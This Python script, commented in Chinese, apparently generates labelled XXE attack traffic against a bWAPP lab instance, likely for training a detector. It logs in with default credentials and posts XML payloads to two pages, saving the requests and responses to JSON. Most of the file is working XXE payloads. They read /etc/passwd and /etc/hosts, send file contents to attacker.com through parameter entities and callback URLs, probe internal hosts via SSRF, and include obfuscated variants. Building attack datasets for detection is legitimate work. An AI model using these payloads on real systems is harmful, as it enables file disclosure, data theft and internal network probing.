import requests
import json
import time
import random


class XXEAttackGenerator:
    def __init__(self, base_url="http://192.168.80.135:8080"):
        self.base_url = base_url
        self.session = requests.Session()
        self.malicious_requests = []
        self.attack_payloads = []

    def load_attack_payloads(self):
        """加载XXE攻击载荷"""
        self.attack_payloads = [
            # 基本XXE - 读取系统文件
            {
                "name": "Basic File Read",
                "payload": '''<?xml version="1.0"?>
<!DOCTYPE data [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>'''
            },

            # 外部实体注入
            {
                "name": "External Entity",
                "payload": '''<?xml version="1.0"?>
<!DOCTYPE test [
<!ENTITY % ext SYSTEM "http://attacker.com/malicious.dtd">
%ext;
]>
<data>test</data>'''
            },

            # SSRF攻击
            {
                "name": "SSRF Attack",
                "payload": '''<?xml version="1.0"?>
<!DOCTYPE data [
<!ENTITY xxe SYSTEM "http://internal-server:8080/">
]>
<data>&xxe;</data>'''
            },

            # 参数实体
            {
                "name": "Parameter Entity",
                "payload": '''<?xml version="1.0"?>
<!DOCTYPE data [
<!ENTITY % param1 SYSTEM "file:///etc/passwd">
<!ENTITY % param2 "<!ENTITY send SYSTEM 'http://attacker.com/?%param1;'>">
%param2;
]>
<data>&send;</data>'''
            },

            # 盲注XXE
            {
                "name": "Blind XXE",
                "payload": '''<?xml version="1.0"?>
<!DOCTYPE data [
<!ENTITY % xxe SYSTEM "file:///etc/hosts">
<!ENTITY callhome SYSTEM "http://attacker.com/collect?data=%xxe;">
]>
<data>&callhome;</data>'''
            },

            # CDATA混淆
            {
                "name": "CDATA Obfuscation",
                "payload": '''<?xml version="1.0"?>
<!DOCTYPE data [
<!ENTITY % start "<![CDATA[">
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % end "]]>">
<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
%dtd;
]>
<data>&all;</data>'''
            }
        ]

        # 添加一些变种Payload
        variations = self.generate_payload_variations()
        self.attack_payloads.extend(variations)

    def generate_payload_variations(self):
        """生成Payload变种"""
        variations = []
        base_payloads = [
            '''<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>''',
            '''<!DOCTYPE data [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><data>test</data>'''
        ]

        # 编码变种
        for payload in base_payloads:
            # 大小写变种
            variations.append({
                "name": "Case Variation",
                "payload": payload.upper()
            })

            # 添加注释变种
            commented_payload = payload.replace("<!DOCTYPE", "<!DOCTYPE<!--comment-->")
            variations.append({
                "name": "Commented Variation",
                "payload": commented_payload
            })

            # 空白字符变种
            spaced_payload = payload.replace(" ", "  ").replace("\n", "\n  ")
            variations.append({
                "name": "Spaced Variation",
                "payload": spaced_payload
            })

        return variations

    def login(self):
        """登录bWAPP"""
        login_url = f"{self.base_url}/login.php"
        login_data = {
            "login": "bee",
            "password": "bug",
            "security_level": "0",
            "form": "submit"
        }
        response = self.session.post(login_url, data=login_data)
        return response.status_code == 200

    def execute_attacks(self):
        """执行XXE攻击"""
        xxe_pages = [
            "/xxe-1.php",
            "/xxe-2.php",
        ]

        for page in xxe_pages:
            for attack in self.attack_payloads:
                try:
                    url = f"{self.base_url}{page}"
                    headers = {
                        "Content-Type": "application/xml",
                        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                    }

                    response = self.session.post(url, data=attack["payload"], headers=headers, timeout=10)

                    # 保存攻击信息
                    attack_info = {
                        "url": url,
                        "method": "POST",
                        "headers": dict(headers),
                        "body": attack["payload"],
                        "label": 1,  # 1表示恶意请求
                        "attack_name": attack["name"],
                        "response_status": response.status_code,
                        "response_length": len(response.text),
                        "timestamp": time.time()
                    }

                    self.malicious_requests.append(attack_info)
                    print(f"攻击执行: {attack['name']} - 页面: {page} - 状态码: {response.status_code}")

                    time.sleep(1)  # 避免请求过快

                except Exception as e:
                    print(f"攻击失败: {attack['name']} - 错误: {e}")

    def save_malicious_data(self, filename="malicious_traffic.json"):
        """保存恶意流量数据"""
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.malicious_requests, f, indent=2, ensure_ascii=False)
        print(f"恶意流量数据已保存到: {filename}")


# 使用示例
if __name__ == "__main__":
    attacker = XXEAttackGenerator()
    attacker.load_attack_payloads()

    if attacker.login():
        attacker.execute_attacks()
        attacker.save_malicious_data()